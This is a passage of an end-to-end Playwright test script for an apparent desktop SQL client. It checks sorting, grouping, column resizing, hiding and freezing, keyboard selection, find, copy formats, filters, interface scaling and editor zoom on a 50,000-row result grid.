    await sortedAs(", sorted by customer_id, ascending, then by total, descending");
    assert.equal(await sortGrid.getAttribute("data-sort"), "1:asc,3:desc");
    // The first rows, customer_id to total: customers in order, and each one's totals from
    // the largest down.
    const before = await page.evaluate(() => window.__copied.length);
    await sortGrid.evaluate((el) => {
      el.scrollTop = 0;
      el.scrollLeft = 0;
    });
    await page.mouse.click(...(await sortAt(ID_X, 34 + 12)));
    await page.keyboard.press("ArrowRight");
    await page.keyboard.press("Shift+ArrowRight");
    await page.keyboard.press("Shift+ArrowRight");
    for (let i = 1; i < 200; i++) await page.keyboard.press("Shift+ArrowDown");
    await page.keyboard.press("Control+c");
    const sortedRows = (await copied(before + 1)).trimEnd().split("\n").map((line) => {
      const cells = line.split("\t");
      return { customer: Number(cells[0]), total: Number(cells[cells.length - 1]) };
    });
    assert.equal(sortedRows.length, 200);
    let ties = 0;
    for (let i = 1; i < sortedRows.length; i++) {
      const [a, b] = [sortedRows[i - 1], sortedRows[i]];
      assert.ok(a.customer <= b.customer, `customers in order: ${a.customer} then ${b.customer}`);
      if (a.customer === b.customer) {
        ties += 1;
        assert.ok(a.total >= b.total, `customer ${a.customer}: ${a.total} then ${b.total}`);
      }
    }
    assert.ok(ties > 0, "some customer has several orders among the first rows");
    // Both looks, put on the page for the screenshots alone (as the theme setting does) and
    // put back: the headers' arrows and key numbers are drawn from the theme's colors.
    {
      const themeNow = await page.locator("html").getAttribute("data-theme");
      for (const theme of ["light", "dark"]) {
        await lookOf(theme);
        await shot(`04b1-grid-sorted-two-columns-${theme}`);
      }
      await lookOf(themeNow);
    }
    // A third Shift+click takes the column out; a plain click on another starts over.
    await shiftClickHeader(TOTAL_X);
    await sortedAs(", sorted by customer_id, ascending");
    await shiftClickHeader(TOTAL_X);
    await sortedAs(", sorted by customer_id, ascending, then by total, ascending");
    await clickHeader(ID_X);
    await sortedAs(", sorted by id, ascending");
    await clickHeader(ID_X);
    await clickHeader(ID_X);
    await sortedAs("");
    assert.equal(await sortGrid.getAttribute("data-sort"), "");
    assert.deepEqual(await copyFirstRows(0, 2), ["1", "2"]);
  }

  // Needs (e2e/steps.mjs): on the 50,000-row grid, with the positions the sort step measured.
  step("grouping panel: rows counted by a column, duplicates only, a header dragged in, and a click filters the grid to a group", { needs: ["sort: header clicks sort the 50,000 rows"] });
  {
    // The strip's one button opens the side panel; its Groups tab shows the groups.
    await showSideView(panel, "Groups");
    const groups = panel.getByRole("complementary", { name: "Group rows" });
    await groups.waitFor();
    const addColumn = (name) => groups.getByRole("combobox", { name: "Add a column…" }).selectOption({ label: name });
    const summary = groups.locator(".group-summary");
    const groupRows = () => groups.locator(".group-table tbody tr").evaluateAll((trs) => trs.map((tr) => [...tr.cells].map((td) => td.textContent)));
    const number = (text) => Number(text.replace(/[^0-9]/g, ""));
    // The 50,000 orders by customer: the core counts them, the largest group first.
    await addColumn("customer_id");
    await summary.filter({ hasText: /^\d+ groups in 50,000 rows$/ }).waitFor();
    const byCustomer = await groupRows();
    assert.ok(byCustomer.length > 1, "several customers");
    const counts = byCustomer.map((row) => number(row[1]));
    assert.equal(counts.reduce((sum, n) => sum + n, 0), 50_000, "every row is in a group");
    for (let i = 1; i < counts.length; i++) assert.ok(counts[i - 1] >= counts[i], "the largest groups first");
    assert.match(byCustomer[0][2], /^\d+(\.\d)?%$/);
    {
      const themeNow = await page.locator("html").getAttribute("data-theme");
      for (const theme of ["light", "dark"]) {
        await lookOf(theme);
        await shot(`04c-grouping-panel-${theme}`);
      }
      await lookOf(themeNow);
    }
    // A second column that never repeats: every row its own group, of which the panel shows
    // the first thousand and says so; none is a duplicate.
    await addColumn("id");
    await summary.filter({ hasText: /^50,000 groups in 50,000 rows$/ }).waitFor();
    await groups.getByText("Only the 1,000 largest groups are shown.", { exact: false }).waitFor();
    await groups.getByRole("checkbox", { name: "Duplicates only" }).check();
    await summary.filter({ hasText: /^0 groups with more than one row, in 50,000 rows$/ }).waitFor();
    assert.equal(await groups.locator(".group-table tbody tr").count(), 0);
    await groups.getByRole("checkbox", { name: "Duplicates only" }).uncheck();
    await groups.getByRole("button", { name: "Remove id from the grouping" }).click();
    await summary.filter({ hasText: /^\d+ groups in 50,000 rows$/ }).waitFor();
    // A header dragged to the panel joins the grouping; a click on a header still sorts.
    {
      const target = await groups.boundingBox();
      await page.mouse.move(...(await sortAt(TOTAL_X, 18)));
      await page.mouse.down();
      await page.mouse.move(...(await sortAt(TOTAL_X + 40, 60)), { steps: 4 });
      await page.locator(".group-ghost", { hasText: "total" }).waitFor();
      await page.mouse.move(target.x + target.width / 2, target.y + target.height / 2, { steps: 8 });
      await page.mouse.up();
      await groups.locator(".group-chip", { hasText: "total" }).waitFor();
      await page.locator(".group-ghost").waitFor({ state: "detached" });
      await sortedAs("");
      await groups.getByRole("button", { name: "Remove total from the grouping" }).click();
      await groups.locator(".group-chip", { hasText: "total" }).waitFor({ state: "detached" });
      await clickHeader(ID_X);
      await sortedAs(", sorted by id, ascending");
      await clickHeader(ID_X);
      await sortedAs(", sorted by id, descending");
      await clickHeader(ID_X);
      await sortedAs("");
    }
    // A click on a group filters the grid to its rows, through the column filters.
    await summary.filter({ hasText: /^\d+ groups in 50,000 rows$/ }).waitFor();
    const [customer, customerRows] = (await groupRows())[0];
    await groups.locator(".group-table tbody tr").first().getByRole("button").click();
    await panel.locator(".filter-chip", { hasText: `customer_id = ${customer}` }).waitFor();
    await panel.locator(`.grid-scroller[aria-label^="Result with ${customerRows} rows"]`).waitFor();
    // The panel now groups what the grid shows: that one customer.
    await summary.filter({ hasText: new RegExp(`^1 group in ${customerRows} rows$`) }).waitFor();
    await shot("04c-grouping-filtered");
    await panel.getByRole("button", { name: "Reset filters" }).click();
    await panel.locator(".filter-chip").first().waitFor({ state: "detached" });
    await sortedAs("");
    await summary.filter({ hasText: /^\d+ groups in 50,000 rows$/ }).waitFor();
    await groups.getByRole("button", { name: "Close the groups (Esc)" }).click();
    await groups.waitFor({ state: "detached" });
  }

  // Needs (e2e/steps.mjs): on the 50,000-row grid, with the positions the sort step measured.
  step("columns: drag a header edge to resize, double-click it to fit the content", { needs: ["sort: header clicks sort the 50,000 rows"] });
  const widthsNow = async () => (await sortGrid.getAttribute("data-column-widths")).split(",").map(Number);
  const [idWidth, customerWidth, createdWidth] = await widthsNow();
  const createdBox = await settledBox(sortGrid);
  const createdEdge = createdBox.x + ROW_GUTTER_50K + idWidth + customerWidth + createdWidth;
  await page.mouse.move(createdEdge - 1, createdBox.y + 18);
  await page.mouse.down();
  await page.mouse.move(createdEdge + 60, createdBox.y + 18, { steps: 5 });
  await page.mouse.up();
  assert.equal((await widthsNow())[2], createdWidth + 61);
  await sortedAs("");
  // "created" holds 10-character dates: fitting makes it narrower than its initial width.
  await page.mouse.dblclick(...(await sortAt(ROW_GUTTER_50K + idWidth + customerWidth + createdWidth + 61, 18)));
  await page.waitForFunction(([el, width]) => Number(el.getAttribute("data-column-widths").split(",")[2]) < width, [await sortGrid.elementHandle(), createdWidth]);
  const fitted = (await widthsNow())[2];
  assert.ok(fitted < createdWidth && fitted > 60, `fitted width ${fitted}`);
  await sortedAs("");

  // Needs (e2e/steps.mjs): on the 50,000-row grid, with the positions the sort step measured.
  step("jump to column: Ctrl+Shift+J, type, Enter", { needs: ["sort: header clicks sort the 50,000 rows"] });
  await page.mouse.click(...(await sortAt(ID_X, 34 + 12)));
  await page.keyboard.press("Control+Shift+J");
  const jump = panel.getByRole("dialog", { name: "Jump to column" });
  await jump.getByRole("textbox").fill("tot");
  assert.deepEqual(await jump.getByRole("option").allInnerTexts(), ["total"]);
  await page.keyboard.press("Enter");
  await jump.waitFor({ state: "detached" });
  {
    const before = await page.evaluate(() => window.__copied.length);
    await page.keyboard.press("Control+Shift+c");
    assert.equal((await copied(before + 1)).split("\n")[0], "total");
  }

  // Needs (e2e/steps.mjs): on the 50,000-row grid, with the positions the sort step measured.
  step("grid: spreadsheet keys select cells, rows and columns, and the footer counts them", { needs: ["sort: header clicks sort the 50,000 rows"] });
  const selectionText = panel.locator(".grid-selection");
  const topLeftCell = async () => page.mouse.click(...(await sortAt(ID_X, 34 + 12)));
  await sortGrid.evaluate((el) => {
    el.scrollTop = 0;
    el.scrollLeft = 0;
  });
  await topLeftCell();
  await selectionText.getByText("1 cell selected", { exact: true }).waitFor();
  await page.keyboard.press("Shift+ArrowDown");
  await page.keyboard.press("Shift+ArrowDown");
  await page.keyboard.press("Shift+ArrowRight");
  await selectionText.getByText("3 rows × 2 columns selected (6 cells)", { exact: true }).waitFor();
  await page.keyboard.press("Shift+Space");
  await selectionText.getByText("3 rows selected", { exact: true }).waitFor();
  await topLeftCell();
  await page.keyboard.press("Control+Space");
  await selectionText.getByText("1 column selected", { exact: true }).waitFor();
  // Ctrl+arrows go to the edge; Ctrl+Shift+arrows select up to it.
  await topLeftCell();
  await page.keyboard.press("Control+ArrowDown");
  {
    const before = await page.evaluate(() => window.__copied.length);
    await page.keyboard.press("Control+c");
    // One cell copies as its value alone, with no line break after it (SDB-244).
    assert.equal(await copied(before + 1), "50000");
  }
  await page.keyboard.press("Control+Shift+ArrowUp");
  await selectionText.getByText("1 column selected", { exact: true }).waitFor();
  // From the last row: to the last column of that row.
  await page.keyboard.press("Control+Shift+End");
  await selectionText.getByText("1 row selected", { exact: true }).waitFor();
  await page.keyboard.press("Control+Home");
  await selectionText.getByText("1 cell selected", { exact: true }).waitFor();
  await page.keyboard.press("Shift+End");
  await selectionText.getByText("1 row selected", { exact: true }).waitFor();
  {
    // A row of several cells keeps its final line break, as spreadsheets paste rows.
    const before = await page.evaluate(() => window.__copied.length);
    await page.keyboard.press("Control+c");
    const row = await copied(before + 1);
    assert.ok(row.includes("\t") && row.endsWith("\n") && row.indexOf("\n") === row.length - 1, JSON.stringify(row));
  }
  await page.keyboard.press("Control+a");
  await selectionText.getByText("All 50,000 rows selected", { exact: true }).waitFor();
  // Ctrl+click on a header selects the column instead of sorting.
  await page.keyboard.down("Control");
  await clickHeader(TOTAL_X);
  await page.keyboard.up("Control");
  await selectionText.getByText("1 column selected", { exact: true }).waitFor();
  await sortedAs("");
  await shot("04b2-grid-column-selected");

  // Needs (e2e/steps.mjs): on the 50,000-row grid, with the positions the sort step measured.
  step("grid: hide a column from its header, the footer shows it, the chooser brings it back", { needs: ["sort: header clicks sort the 50,000 rows"] });
  const CUSTOMER_X = ROW_GUTTER_50K + (await widthsNow())[0] + 20;
  await page.mouse.click(...(await sortAt(CUSTOMER_X, 18)), { button: "right" });
  const headerMenu = panel.locator(".result-grid-menu");
  await headerMenu.getByRole("menuitem", { name: "Hide customer_id" }).click();
  await headerMenu.waitFor({ state: "detached" });
  assert.equal((await widthsNow())[1], 0, "customer_id has no width while hidden");
  const hiddenButton = panel.locator(".grid-footer .grid-hidden");
  await hiddenButton.getByText("1 hidden column", { exact: true }).waitFor();
  // The corner selects the loaded rows beyond the viewport and returns keyboard input to the grid.
  await topLeftCell();
  const corner = panel.getByRole("button", { name: "Select all cells", exact: true });
  assert.equal(await corner.getAttribute("title"), "Select all cells (Ctrl+A)");
  await corner.click();
  await selectionText.getByText("All 50,000 rows selected", { exact: true }).waitFor();
  assert.ok(await sortGrid.evaluate(el => el === document.activeElement));
  // Selections and copies skip it: id, then created.
  await topLeftCell();
  await page.keyboard.press("Shift+ArrowRight");
  await selectionText.getByText("1 row × 2 columns selected (2 cells)", { exact: true }).waitFor();
  {
    const before = await page.evaluate(() => window.__copied.length);
    await page.keyboard.press("Control+Shift+c");
    const [header, row] = (await copied(before + 1)).trimEnd().split("\n");
    assert.equal(header, "id\tcreated");
    assert.match(row, /^1\t\d{4}-\d{2}-\d{2}/);
  }
  await shot("04b3-grid-hidden-column");
  await hiddenButton.click();
  const chooser = panel.getByRole("dialog", { name: "Columns" });
  await chooser.getByRole("searchbox").fill("cust");
  await chooser.getByRole("checkbox", { name: "customer_id" }).check();
  await hiddenButton.waitFor({ state: "detached" });
  assert.ok((await widthsNow())[1] > 0, "customer_id is shown again");
  await page.keyboard.press("Escape");
  await chooser.waitFor({ state: "detached" });

  // Needs (e2e/steps.mjs): on the 50,000-row grid, with the positions the sort step measured.
  step("grid: freeze the first column, it stays while the others scroll", { needs: ["sort: header clicks sort the 50,000 rows"] });
  // "total" made wide enough for the grid to scroll sideways.
  const totalBox = await settledBox(sortGrid);
  const totalEdge = totalBox.x + ROW_GUTTER_50K + (await widthsNow()).reduce((a, b) => a + b, 0);
  await page.mouse.move(totalEdge - 1, totalBox.y + 18);
  await page.mouse.down();
  await page.mouse.move(totalEdge + 1200, totalBox.y + 18, { steps: 5 });
  await page.mouse.up();
  await sortedAs("");
  assert.ok((await sortGrid.evaluate((el) => el.scrollWidth - el.clientWidth)) > 400, "the grid scrolls sideways");
  await page.mouse.click(...(await sortAt(ID_X, 18)), { button: "right" });
  await headerMenu.getByRole("menuitemcheckbox", { name: "Freeze first column" }).click();
  assert.equal(await scrollGridTo(sortGrid, 400), 400);
  await page.mouse.click(...(await sortAt(ID_X, 34 + 12)));
  {
    const before = await page.evaluate(() => window.__copied.length);
    await page.keyboard.press("Control+c");
    assert.equal(await copied(before + 1), "1", "the frozen id column is still under the pointer");
  }
  await shot("04b4-grid-frozen");
  await page.mouse.click(...(await sortAt(ID_X, 18)), { button: "right" });
  const unfreeze = headerMenu.getByRole("menuitemcheckbox", { name: "Freeze first column" });
  assert.equal(await unfreeze.getAttribute("aria-checked"), "true");
  await unfreeze.click();
  // Unfrozen, the same place shows a column that scrolled in.
  await page.mouse.click(...(await sortAt(ID_X, 34 + 12)));
  {
    const before = await page.evaluate(() => window.__copied.length);
    await page.keyboard.press("Control+c");
    assert.notEqual((await copied(before + 1)).trimEnd(), "1", "id scrolled away");
  }
  // Fit "total" back to its content, from its edge at the far right.
  const farLeft = await scrollGridTo(sortGrid, await sortGrid.evaluate((el) => el.scrollWidth - el.clientWidth));
  await page.mouse.dblclick(...(await sortAt(ROW_GUTTER_50K + (await widthsNow()).reduce((a, b) => a + b, 0) - farLeft - 1, 18)));
  await page.waitForFunction((el) => Number(el.getAttribute("data-column-widths").split(",")[3]) <= 400, await sortGrid.elementHandle());
  assert.ok((await widthsNow())[3] < 400, "total fitted back");
  await sortGrid.evaluate((el) => (el.scrollLeft = 0));
  await sortedAs("");

  // Needs (e2e/steps.mjs): on the 50,000-row grid.
  step("grid look: zebra rows switched off in Settings repaint the grid", { needs: ["sort: header clicks sort the 50,000 rows in the core and undo it"] });
  const createdRight = ROW_GUTTER_50K + (await widthsNow()).slice(0, 3).reduce((a, b) => a + b, 0) - 4;
  const rowY = (row) => 34 + row * 24 + 12;
  assert.notEqual(await pixel(panel, createdRight, rowY(3)), await pixel(panel, createdRight, rowY(4)), "odd rows are tinted");
  await setGridLook({ zebra: false });
  assert.equal(await pixel(panel, createdRight, rowY(3)), await pixel(panel, createdRight, rowY(4)), "no tint without zebra rows");
  await setGridLook({ zebra: true });

  // Needs (e2e/steps.mjs): reads the zebra step's row positions.
  step("interface size: the largest draws every screen bigger with no text cut off, and the editor zooms in and back", { needs: ["grid look: zebra rows"] });
  {
    // Text in `selector` that a box which does not scroll cuts off (SDB-389): a text node's
    // box partly outside an ancestor that hides its overflow. Cut short with an ellipsis is
    // meant (long names, ui-guidelines); hidden whole (a collapsed panel) is not cut off.
    const cutOff = (selector) => page.evaluate((selector) => {
      const found = [];
      for (const root of document.querySelectorAll(selector)) {
        const walker = document.createTreeWalker(root, NodeFilter.SHOW_TEXT);
        for (let node = walker.nextNode(); node; node = walker.nextNode()) {
          const owner = node.parentElement;
          if (!node.textContent.trim() || !owner?.checkVisibility({ visibilityProperty: true, opacityProperty: true })) continue;
          const range = document.createRange();
          range.selectNodeContents(node);
          const text = range.getBoundingClientRect();
          if (text.width < 1 || text.height < 1) continue;
          let ellipsis = false;
          for (let box = owner; box && box !== document.body; box = box.parentElement) {
            const style = getComputedStyle(box);
            const rect = box.getBoundingClientRect();
            // Read only by screen readers.
            if (rect.width <= 1 || rect.height <= 1) break;
            if (style.textOverflow === "ellipsis") ellipsis = true;
            const clips = (overflow) => overflow === "hidden" || overflow === "clip";
            const outside = (a0, a1, b0, b1) => a0 < b0 - 1 || a1 > b1 + 1;
            const disjoint = text.bottom <= rect.top || text.top >= rect.bottom || text.right <= rect.left || text.left >= rect.right;
            if (disjoint) break;
            const cutY = clips(style.overflowY) && outside(text.top, text.bottom, rect.top, rect.bottom);
            const cutX = clips(style.overflowX) && !ellipsis && outside(text.left, text.right, rect.left, rect.right);
            if (cutY || cutX) {
              found.push(`${cutY ? "height" : "width"}: "${node.textContent.trim().slice(0, 40)}" in ${box.tagName.toLowerCase()}.${[...box.classList].join(".")}`);
              break;
            }
            // A box that scrolls shows the rest when scrolled.
            if (["auto", "scroll"].includes(style.overflowY) || ["auto", "scroll"].includes(style.overflowX)) break;
          }
        }
      }
      return found;
    }, selector);
    const ratio = () => page.evaluate(() => window.devicePixelRatio);
    const normalRatio = await ratio();
    // Playwright's screenshot of a zoomed page keeps only its top-left corner (CSS pixels taken
    // as device pixels): the whole window, as it is on screen, comes from CDP itself.
    const cdp = await page.context().newCDPSession(page);
    const windowShot = async (name) => {
      await settled();
      const { data } = await cdp.send("Page.captureScreenshot", { format: "png" });
      writeFileSync(join(shots, `${name}.png`), Buffer.from(data, "base64"));
    };
    // A box wholly inside the window (nothing of it beyond an edge, where no scroll reaches).
    const inWindow = (selector) => page.locator(selector).evaluate((element) => {
      const box = element.getBoundingClientRect();
      return box.left >= 0 && box.top >= 0 && box.right <= window.innerWidth + 0.5 && box.bottom <= window.innerHeight + 0.5;
    });
    const sizeSelect = (dialog) => dialog.locator('select[name="interfaceSize"]');
    const openSettings = async () => {
      // Ctrl+, : the keyboard, so nothing depends on where a click lands at another scale.
      await page.keyboard.press("Control+,");
      const dialog = page.locator(".settings-dialog");
      await dialog.waitFor();
      await dialog.locator(".settings-nav button:nth-child(1)").evaluate((button) => button.click());
      await sizeSelect(dialog).waitFor();
      return dialog;
    };
    const closeSettings = async (dialog) => {
      await page.keyboard.press("Escape");
      await dialog.waitFor({ state: "detached" });
    };
    const chooseSize = async (dialog, size) => {
      await sizeSelect(dialog).selectOption(String(size));
      await page.waitForFunction(([normal, size]) => Math.abs(window.devicePixelRatio - (normal * size) / 100) < 0.01 && !document.querySelector('select[name="interfaceSize"]')?.matches(":disabled"), [normalRatio, size]);
      // Two frames: the layout and the grid's repaint at the new ratio.
      await page.evaluate(() => new Promise((done) => requestAnimationFrame(() => requestAnimationFrame(done))));
    };
    await sortGrid.evaluate((el) => (el.scrollTop = 0));
    let dialog = await openSettings();
    const steps = await sizeSelect(dialog).locator("option").evaluateAll((options) => options.map((option) => Number(option.value)));
    assert.deepEqual(steps, [90, 100, 110, 125, 150], "the core's interface sizes");
    assert.equal(await sizeSelect(dialog).inputValue(), "100");
    await chooseSize(dialog, 150);
    assert.equal(await page.evaluate(() => window.__TAURI_INTERNALS__.invoke("get_interface_size")), 150, "saved");
    // A dialog: Settings itself, every category's text whole.
    assert.deepEqual(await cutOff(".settings-dialog"), [], "the settings dialog at 150 %");
    assert.ok(await inWindow(".settings-dialog"), "the settings dialog fits in the window at 150 %");
    await windowShot("sdb-389-settings-largest-light");
    await closeSettings(dialog);
    // The explorer, the tab strip, the editor's bars, the results' toolbar and status line.
    assert.deepEqual(await cutOff("#connections-sidebar"), [], "the explorer at 150 %");
    assert.deepEqual(await cutOff(".tabbar"), [], "the tab strip at 150 %");
    assert.deepEqual(await cutOff(".tab-panel:not([hidden])"), [], "the editor and its results at 150 %");
    // The grid is a canvas: drawn at the new ratio (sharp), its rows as tall as at 100 % in CSS
    // pixels (so 1.5 times on screen), its spacer under the engines' cap in zoomed pixels.
    const canvasNow = await sortGrid.evaluate((scroller) => {
      const canvas = scroller.closest(".tab-panel").querySelector(".grid-canvas");
      return { width: canvas.width, expected: Math.round(scroller.clientWidth * window.devicePixelRatio), spacer: scroller.firstElementChild.getBoundingClientRect().height, spacerStyle: parseFloat(scroller.firstElementChild.style.height) };
    });
    assert.equal(canvasNow.width, canvasNow.expected, "the grid's canvas follows the ratio");
    assert.ok(canvasNow.spacer >= canvasNow.spacerStyle - 1, `the spacer is not cut short: ${JSON.stringify(canvasNow)}`);
    assert.notEqual(await pixel(panel, createdRight, rowY(3)), await pixel(panel, createdRight, rowY(4)), "the rows are where the grid draws them, at 150 % too");
    // How tall an element the engine lays out at this ratio: the grid's spacer stays under it.
    const tallest = await page.evaluate(() => {
      const probe = document.createElement("div");
      probe.style.cssText = "position:absolute;left:0;top:0;width:1px;height:30000000px;visibility:hidden";
      document.body.append(probe);
      const height = probe.getBoundingClientRect().height;
      probe.remove();
      return height;
    });
    // WebView2 lays out about 33,554,430 zoomed pixels at most (22,369,620 CSS px at 1.5x): the
    // grid's tallest spacer at this ratio (`maxSpacerH`) must fit.
    const largest = await ratio();
    console.log(`  a 30,000,000 px element at ${largest}x is laid out ${tallest} px tall`);
    assert.ok(tallest >= Math.floor(30_000_000 / Math.max(1, largest)), "the grid's tallest spacer fits at this ratio");
    await windowShot("sdb-389-largest-light");
    // The same in the dark theme (screenshots for review), then back as it was.
    dialog = await openSettings();
    const themeBefore = await dialog.locator('input[name="theme"]:checked').getAttribute("value");
    await dialog.locator('input[name="theme"][value="dark"]').evaluate((input) => input.click());
    await page.waitForFunction(() => document.documentElement.dataset.theme === "dark");
    await windowShot("sdb-389-settings-largest-dark");
    await closeSettings(dialog);
    await page.evaluate(() => new Promise((done) => requestAnimationFrame(() => requestAnimationFrame(done))));
    assert.deepEqual(await cutOff("#connections-sidebar, .tabbar, .tab-panel:not([hidden])"), [], "the dark theme at 150 %");
    await windowShot("sdb-389-largest-dark");
    dialog = await openSettings();
    await dialog.locator(`input[name="theme"][value="${themeBefore}"]`).evaluate((input) => input.click());
    await page.waitForFunction((theme) => document.querySelector(`input[name="theme"][value="${theme}"]`)?.checked && !document.querySelector('input[name="theme"]')?.matches(":disabled"), themeBefore);
    await chooseSize(dialog, 100);
    await closeSettings(dialog);
    assert.equal(await ratio(), normalRatio, "back to the normal size");
    assert.equal(await page.evaluate(() => window.__TAURI_INTERNALS__.invoke("get_interface_size")), 100);

    // The editor's zoom: Ctrl+= and Ctrl+- step it, Ctrl+0 goes back; each step is saved, and
    // the webview's own zoom never moves.
    const editorPreferences = () => page.evaluate(async () => (await window.__TAURI_INTERNALS__.invoke("get_editor_preferences")));
    const base = await editorPreferences();
    assert.equal(base.zoom, 100);
    const editorFont = () => panel.locator(".cm-editor").evaluate((editor) => parseFloat(getComputedStyle(editor).fontSize));
    const zoomedTo = async (zoom) => {
      const size = Math.round((base.fontSize * zoom) / 100);
      await page.waitForFunction(([size]) => parseFloat(getComputedStyle(document.querySelector(".tab-panel:not([hidden]) .cm-editor")).fontSize) === size, [size]);
      await page.waitForFunction(async (zoom) => (await window.__TAURI_INTERNALS__.invoke("get_editor_preferences")).zoom === zoom, zoom, { polling: 100 });
      assert.equal((await editorPreferences()).zoom, zoom, `zoom ${zoom} saved`);
    };
    assert.equal(await editorFont(), base.fontSize);
    await panel.locator(".cm-content").click();
    await page.keyboard.press("Control+Equal");
    await zoomedTo(110);
    await page.keyboard.press("Control+Equal");
    await zoomedTo(125);
    // The + key (Shift+= here) zooms in too.
    await page.keyboard.press("Control+Shift+Equal");
    await zoomedTo(150);
    await page.keyboard.press("Control+Minus");
    await zoomedTo(125);
    assert.equal(await ratio(), normalRatio, "the webview's own zoom did not move");
    await windowShot("sdb-389-editor-zoomed");
    // Outside the editor the keys do nothing.
    await sortGrid.focus();
    await page.keyboard.press("Control+Equal");
    await twoFrames();
    assert.equal(await editorFont(), Math.round((base.fontSize * 125) / 100), "the grid does not zoom the editor");
    assert.equal((await editorPreferences()).zoom, 125, "nor saves a zoom");
    assert.equal(await ratio(), normalRatio, "nor the webview");
    await panel.locator(".cm-content").click();
    await page.keyboard.press("Control+0");
    await zoomedTo(100);
    assert.equal(await editorFont(), base.fontSize, "back to the size chosen in Settings");
  }

  // Needs (e2e/steps.mjs): on the 50,000-row grid, with the positions the sort step measured.
  step("find: Ctrl+F searches the 50,000 rows in the core, Enter and F3 step through the matches", { needs: ["sort: header clicks sort the 50,000 rows"] });
  await sortGrid.evaluate((el) => {
    el.scrollTop = 0;
    el.scrollLeft = 0;
  });
  await topLeftCell();
  await page.keyboard.press("Control+f");
  const findBar = panel.getByRole("search", { name: "Find in results" });
  const findStatus = findBar.getByRole("status");
  // 4999, 14999, 24999, 34999, 44999 and 49990–49999: only ids hold it.
  await findBar.getByRole("searchbox").fill("4999");
  await findStatus.getByText("1 of 15", { exact: true }).waitFor();
  await page.keyboard.press("Enter");
  await findStatus.getByText("2 of 15", { exact: true }).waitFor();
  await sortGrid.focus();
  {
    // The active cell follows the match.
    const before = await page.evaluate(() => window.__copied.length);
    await page.keyboard.press("Control+c");
    assert.equal(await copied(before + 1), "14999");
  }
  await page.keyboard.press("F3");
  await findStatus.getByText("3 of 15", { exact: true }).waitFor();
  await page.keyboard.press("Shift+F3");
  await page.keyboard.press("Shift+F3");
  await page.keyboard.press("Shift+F3");
  // Before the first comes the last.
  await findStatus.getByText("15 of 15", { exact: true }).waitFor();
  await shot("04b5-grid-find");
  // Hidden columns are not searched.
  await page.mouse.click(...(await sortAt(ID_X, 18)), { button: "right" });
  await headerMenu.getByRole("menuitem", { name: "Hide id" }).click();
  await findStatus.getByText("No results", { exact: true }).waitFor();
  await hiddenButton.click();
  await chooser.getByRole("button", { name: "Show all" }).click();
  await page.keyboard.press("Escape");
  await findStatus.getByText(/^\d+ of 15$/).waitFor();
  await findBar.getByRole("searchbox").focus();
  await page.keyboard.press("Escape");
  await findBar.waitFor({ state: "detached" });

  // Needs (e2e/steps.mjs): on the 50,000-row grid, with the positions the sort step measured.
  step("copy: an HTML table, column names quoted, and every value of a column as an IN list", { needs: ["sort: header clicks sort the 50,000 rows", "grid: hide a column from its header"] });
  // The search scrolled to its last match: back to the first rows, once the browser has
  // delivered the scroll and drawn two frames.
  await sortGrid.evaluate((el) => new Promise((done) => {
    el.scrollTop = 0;
    el.scrollLeft = 0;
    requestAnimationFrame(() => requestAnimationFrame(done));
  }));
  await topLeftCell();
  await page.keyboard.press("Shift+ArrowRight");
  await page.keyboard.press("Shift+ArrowDown");
  await page.mouse.click(...(await sortAt(ID_X, 34 + 12)), { button: "right" });
  const cellMenu = panel.locator(".result-grid-menu");
  {
    const before = await page.evaluate(() => window.__copied.length);
    await cellMenu.getByRole("menuitem", { name: "Copy ▸" }).hover();
    await panel.getByRole("menuitem", { name: "Copy as HTML table" }).click();
    const html = await copied(before + 1);
    assert.ok(html.startsWith("<table>\n  <thead>\n    <tr><th>id</th><th>customer_id</th></tr>"), html);
    assert.match(html, /<tr><td>1<\/td><td>\d+<\/td><\/tr>\n    <tr><td>2<\/td>/);
  }
  await page.mouse.click(...(await sortAt(ID_X, 34 + 12)), { button: "right" });
  {
    const before = await page.evaluate(() => window.__copied.length);
    await cellMenu.getByRole("menuitem", { name: "Copy column names ▸" }).hover();
    await panel.getByRole("menuitem", { name: "Quoted for this database" }).click();
    assert.equal(await copied(before + 1), '"id", "customer_id"');
  }
  await page.mouse.click(...(await sortAt(CUSTOMER_X, 18)), { button: "right" });
  {
    const before = await page.evaluate(() => window.__copied.length);
    await headerMenu.getByRole("menuitem", { name: "Copy all values as SQL IN list" }).click();
    const list = await copied(before + 1);
    assert.match(list, /^\(\d+(, \d+)*\)$/);
    const values = list.slice(1, -1).split(", ");
    assert.equal(new Set(values).size, values.length, "each customer once");
    assert.ok(values.length > 100 && values.length <= 500, `${values.length} customers`);
  }

  // Needs (e2e/steps.mjs): on the 50,000-row grid, with the positions the sort step measured.
  step("filter by this value: contains, from the cell menu, on the loaded rows", { needs: ["sort: header clicks sort the 50,000 rows"] });
  await page.mouse.click(...(await sortAt(ID_X, 34 + 12)), { button: "right" });
  await openSubmenu(cellMenu.getByRole("menuitem", { name: "Filter ▸" }));
  await panel.getByRole("menuitem", { name: "id contains '1'" }).click();
  await panel.locator(".filter-chip", { hasText: "id contains '1'" }).waitFor();
  await panel.locator(ROWS, { hasText: /^[\d,]+ of 50,000 rows/ }).waitFor();
  await panel.getByRole("button", { name: "Reset filters" }).click();
  await panel.locator(ROWS, { hasText: /^50,000 rows/ }).waitFor();

  // Needs (e2e/steps.mjs): on the 50,000-row grid, with the positions the sort step measured.
  step("filter: the core keeps the rows with the text, sorting and copy follow", { needs: ["sort: header clicks sort the 50,000 rows in the core and undo it"] });
  const filterBox = panel.getByRole("searchbox", { name: "Filter rows" });
  await filterBox.fill("4999");
  await panel.locator(ROWS, { hasText: "15 of 50,000 rows" }).waitFor();
  assert.deepEqual(await copyFirstRows(0, 3), ["4999", "14999", "24999"]);
  // Two quick clicks: the second cycles from the first even before the core answers.
  await clickHeader(ID_X);
  await clickHeader(ID_X);
  await panel.locator('.grid-scroller[aria-label="Result with 15 rows, sorted by id, descending"]').waitFor();
  assert.deepEqual(await copyFirstRows(0, 2), ["49999", "49998"]);
  await shot("04c-grid-filtered");
  await filterBox.press("Escape");
  await panel.locator(ROWS, { hasText: "50,000 rows" }).waitFor();
  await clickHeader(ID_X);
  await sortedAs("");

  step("error with its position underlined");
  panel = await newQuery("Shop (SQLite)", "select id, total\nfrom ordrs\nwhere total > 100;");
  await run(panel);
  await panel.locator(".messages", { hasText: "ordrs" }).waitFor();
  await panel.locator(".cm-lintRange-error").waitFor();
  await setLanguage("es");
  await panel.locator(".error-box", { hasText: "no such table: ordrs" }).waitFor();
  await page.getByRole("button", { name: "Historial de consultas", exact: true }).waitFor();
  await setLanguage("en");
  await shot("05-error");

